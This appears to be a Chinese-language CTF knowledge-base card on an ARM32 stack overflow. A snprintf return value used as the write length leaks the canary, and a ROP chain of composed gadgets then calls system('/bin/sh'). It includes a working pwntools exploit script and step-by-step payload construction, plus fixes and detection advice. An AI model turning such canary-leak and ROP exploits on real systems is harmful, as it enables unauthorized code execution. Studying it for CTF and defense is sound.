---
id: binary-pwn-stack-arm32-snprintf-write-length-canary-leak-composed-gadget-system
title: ARM32 栈溢出：snprintf 返回值当 write 长度越界读泄漏 canary（read 填满 0x14 缓冲不补 NUL），回填 canary 后经 pop {r4..r10,pc} + pop {r3,pc} + mov r0,r7; blx r3 组合 gadget 调 system
type: scenario
domain: binary
path: binary/pwn/stack
technique: arm32-snprintf-return-write-length-canary-leak-composed-gadget-system
tags:
- pwn
- arm
- arm32
- canary
- stack-overflow
- info-leak
- snprintf
- rop
- gadget
- ret2system
- qemu
- ctf
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1380
  verified_at: '2026-12-18T22:02:46+08:00'
  notes: 已对照原文及图01/02/04/05/06/07/08核对：main_0 的 read(0,&buf,0x14)、snprintf(&s,0x18,'Hello %sJUST For Fun\n',&buf)、write(1,&s,n)、puts('Come On')、read(0,&s,0x100)；cmp r2,r3 断点 R2=R3=0x1c36a200；发20个a回包0x2d=45字节且 hexdump 中 canary 在偏移0x18；gadget 0x10804/0x104a8/0x107f4 与 ROPgadget 图一致；exp 地址 0x21044/0x104fc 与字符串表 system/snprintf/write/Hello %s.../Come On//bin/sh 一致；卡内 PoC 把远程地址换成本地 process，无靶机地址泄漏；原文未给版本、无 CVE。
url: /docs/binary/pwn/stack/binary-pwn-stack-arm32-snprintf-write-length-canary-leak-composed-gadget-system/
draft: false
kb_aliases:
- ARM32 snprintf 返回值当 write 长度
- snprintf 返回值泄漏 canary
- read 填满不补 NUL 的 %s 越界
- ARM32 canary 泄露
- pop {r4-r10, pc}
- pop {r3, pc}
- mov r0, r7; blx r3
- ARM32 组合 gadget ret2system
---

## 一句话结论

ARM32 程序 `n = snprintf(&s, 0x18, "Hello %sJUST For Fun\n", &buf); write(1, &s, n);` 把 snprintf 的返回值（缓冲区足够大时“本应写入的长度”，可大于目标缓冲区）直接当 `write` 长度，同时 `read(0, &buf, 0x14)` 恰好填满 `buf` 不补 NUL 让 `%s` 越界继续读——结果 `write` 从 0x18 字节的 `s` 越界输出到紧邻栈槽，canary 位于输出偏移 24 处（回包 `r[24:28]`）被直接泄出；随后第二个 `read(0, &s, 0x100)` 溢出 `s`，回填 canary 与 4 字节 saved fp 后用 `pop {r4,r5,r6,r7,r8,sb,sl,pc}` 设 `r7=/bin/sh`、`pop {r3,pc}` 设 `r3=system`、`mov r0,r7; blx r3` 合成 `system("/bin/sh")` 拿 shell。

## 原理

- **保护**（checksec）：Arch `arm-32-little`；RELRO: Partial；Stack: Canary found；NX enabled；No PIE（基址 0x10000）。
- **漏洞函数**（IDA 视图，原文 main）：
  ```c
  int n;            // ST04_4
  char buf;         // [sp+8h]  [bp-34h]  0x14 字节
  char s;           // [sp+1Ch] [bp-20h]  0x18 字节
  sub_1066C();
  memset(&s, 0, 0x18u);
  memset(&buf, 0, 0x14u);
  read(0, &buf, 0x14u);                                  // 恰好填满，不补 NUL
  n = snprintf(&s, 0x18u, "Hello %sJUST For Fun\n", &buf);
  write(1, &s, n);                                       // n 是“本应写入长度”，可 > 0x18
  puts("Come On");
  read(0, &s, 0x100u);                                   // 栈溢出
  ```
- **栈布局**（与原文 exp/调试一致）：`s` 在 bp-0x20 占 0x18（24）字节；canary（IDA 的 var_8）在 bp-0x8，即距 `s` 起点恰好 24 字节；其后 4 字节是 saved fp（exp 填 0xdeadbeef），再后 4 字节是返回地址。原文在 `cmp r2, r3` 断点处看到 canary=0x1c36a200（内存字节 00 a2 36 1c）。
- **为什么泄 canary（核心）**：
  - `snprintf` 被截断时返回的是“假设缓冲区够大时应写入的字符数”（不含 NUL），不是实际写入的 0x17+1。这里限长 0x18，而格式化结果一定超过它，返回值 n 大于 0x18。
  - `write(1, &s, n)` 直接按 n 从 `s` 读数；n=37（发 18 个 a）或 n=45（发 20 个 a）时，`s`（24 字节）后面的栈槽被一并输出，第 24–28 字节就是 canary。exp 取回包前 4 字节前缀后按 `r[24:28]` 切出 canary。
  - 为什么 n 能到 45：`read` 读满 0x14 的 `buf` 且 `memset` 已清零，`buf` 末尾没有 NUL；`%s` 越过 `buf` 继续读到相邻的 `s`。原文实测发 20 个 a 时回包 0x2d=45 字节，正好是 6（"Hello "）+20（a）+6（snprintf 刚写入 `s` 的 "Hello " 前缀被 `%s` 回读）+13（"JUST For Fun\n"）；发 18 个 a 时 `buf[18..19]` 保持 0，`%s` 停在 18 个 a，n=37，仍足以覆到 canary（24..27）。
  - 也就是说本泄漏有两层：① `snprintf` 返回值≠实际写入长度、被当 `write` 长度（主因）；② `read` 不补 NUL 让 `%s` 越界读（放大 n）。任一层去掉都可能堵住。
- **为什么能溢出**：第二个 `read(0, &s, 0x100)` 长度固定 0x100 而 `s` 只有 0x18；知道 canary 后可原样回填通过函数尾声的 canary 检查（原文在 `cmp r2, r3` 处比对 r2/r3）。
- **ARM32 传参与组合 gadget**：ARM32 用 r0–r3 传参，返回地址在栈上由尾声弹入 pc。该二进制没有 `pop {r0, pc}` 类直接设参 gadget，但有：
  - 0x00010804 `pop {r4, r5, r6, r7, r8, sb, sl, pc}`（sb=r9、sl=r10，共弹 7 寄存器 + pc）；
  - 0x000104a8 `pop {r3, pc}`（0x104a0 处 `push {r3,lr}; bl ...; pop {r3,pc}` 的弹栈段）；
  - 0x000107f4 `mov r0, r7 ; blx r3`。
  而 `.data` 有 `/bin/sh`（0x21044）、导入的 system 入口 0x104fc。于是 r7 放 `/bin/sh` 指针、r3 放 system，跳到 `mov r0, r7; blx r3` 即执行 `system("/bin/sh")`。`blx r3` 会把返回地址写 LR 属调用语义，返回后还会走到 `cmp r4, r6; bne ...; pop {r4, r5, r6, r7, r8, sb, sl, pc}`（r4=r6=0 时不跳），链可继续。

## 触发条件

- ARM32（`arm-32-little`，可用 `qemu-arm -L /usr/arm-linux-gnueabi` 跑）ELF，开启栈 canary 且无 PIE（或已泄基址）。
- 代码把 `snprintf` 返回值直接当 `write`/输出长度，且格式化结果超过目标缓冲（如带 `%s` 拼接固定长后缀）；源缓冲由 `read` 填满且未补 NUL 更易放大返回值。
- 输出缓冲 `s` 紧邻 canary（同栈帧、偏移固定），使越界输出能命中它。
- 另有长度大于缓冲区的 `read`/拷贝形成栈溢出。
- 二进制内有可设 r7/r3 的弹栈 gadget 与 `mov r0, r7; blx r3`（或等价“搬寄存器+间接调用”），并有 system 与 `/bin/sh`。

## 利用步骤

1. 逆向 main：确认 `buf`（0x14）/`s`（0x18）偏移、canary 在 `s+24`、第二处 read 长度 0x100；用 `qemu-arm -g 端口 ./pwn` + `gdb-multiarch` 在 canary 的 `cmp r2, r3` 处核对 canary 值（原文 0x1c36a200）。
2. 第一轮只发 18 个 `a`，收包 `r`，`canary = r[24:28]`（回包前 24 字节是截断后的 `s`：`"Hello "` + 17 个 a + 1 个 NUL）。
3. ROPgadget 找三件套：0x10804 `pop {r4,r5,r6,r7,r8,sb,sl,pc}`、0x104a8 `pop {r3,pc}`、0x107f4 `mov r0,r7; blx r3`；自字符串表/数据段取 `/bin/sh`=0x21044 和 system=0x104fc。
4. 拼载荷：`b'A'*24 + canary + p32(0xdeadbeef) + p32(0x10804) + [r4,r5,r6,r7,r8,sb,sl]=[0,0,0,0x21044,0,0,0] + p32(0x104a8) + p32(0x104fc) + p32(0x107f4)`。
5. 收到 `Come On\n` 后发送，交互 getshell；`mov r0,r7; blx r3` 处 r0 指向 `/bin/sh`、r3 为 system。

## PoC

```python
from pwn import *

# 本地: qemu-arm -L /usr/arm-linux-gnueabi ./pwn ；远程自行换成 remote(host, port)
p = process(['qemu-arm', '-L', '/usr/arm-linux-gnueabi', './pwn'])
p.recvline()
p.send(b'a' * 18)
r = p.recv()
canary = r[24:28]                     # 原文实测 canary=0x1c36a200 → 字节 00 a2 36 1c
p.recvuntil(b'Come On\n')

pop_big   = 0x00010804                # pop {r4, r5, r6, r7, r8, sb, sl, pc}
pop_r3_pc = 0x000104a8                # pop {r3, pc}
mov_r0_r7 = 0x000107f4                # mov r0, r7 ; blx r3
bin_sh    = 0x00021044                # "/bin/sh"（.data）
system_   = 0x000104fc                # system 导入入口

payload  = p32(pop_big)
payload += p32(0) + p32(0) + p32(0) + p32(bin_sh)   # r4, r5, r6, r7
payload += p32(0) + p32(0) + p32(0)                  # r8, sb, sl
payload += p32(pop_r3_pc)
payload += p32(system_)               # r3 = system
payload += p32(mov_r0_r7)             # pc -> mov r0, r7 ; blx r3

p.send(b'A' * 24 + canary + p32(0xdeadbeef) + payload)
p.interactive()
```

（地址为原文该二进制的值，换题需按反汇编重算；未在本机复跑。）

## 变体与关联

- 同源反向（snprintf 返回值被当 read 长度 → 溢出）：`binary-pwn-stack-snprintf-return-length-read-overflow`。
- 同一组合 gadget 手法（另一题、ret2libc 两轮泄 GOT → system）：`binary-pwn-rop-arm32-composed-gadget-r0-from-r7-blx-r3`。
- ARM32 canary 泄漏的另一原语（`%N$p` 格式化参数 + `pop {r0,pc}` 调后门）：`binary-pwn-stack-arm32-fmt-canary-leak-pop-r0-ret2win-qemu`。
- x86 的“read 不补 NUL、%s 越界读泄栈”：`ctf-pwn-menu-nonul-printf-stack-overread-leak-memcpy-overflow-ret2libc`、`binary-pwn-stack-atoi-negative-length-fprintf-nonul-leak-restore-pointer-ret2system`。
- ARM32 无 canary ret2win 基础形态：`binary-pwn-stack-arm32-ret2win-backdoor-qemu`。
- 变体：有 `pop {r0,pc}` 时可直接设参；snprintf 返回值若与 `sizeof(s)-1` 取 min、或 write 用定长，则泄漏不成立；无 PIE 时可省去基址泄露。

## 检测与防御

- 修复：`write`/`read` 长度不得用 `snprintf` 返回值，改用 `min(ret, sizeof(dst)-1)` 或固定长度；`read` 长度取 `sizeof(buf)-1` 并手动补 `'\0'`。
- 加固：PIE + ASLR 使 gadget 与 `/bin/sh` 地址不可预测；栈 canary 要保证不可泄；ARMv8.5+ 的 BTI/PAC 抬高分用 `blx 寄存器` 的门槛。
- 检测（代码审计）：`n = snprintf(...); write(fd, buf, n)` 这种把返回值直接当长度的写法；`read` 长度等于缓冲大小且随后 `%s` 输出。
- 检测（运行时）：同一连接先收到比输出缓冲更长的回显（含栈字节）后紧跟大长度二次输入，是“先泄 canary 再溢出”的典型交互。
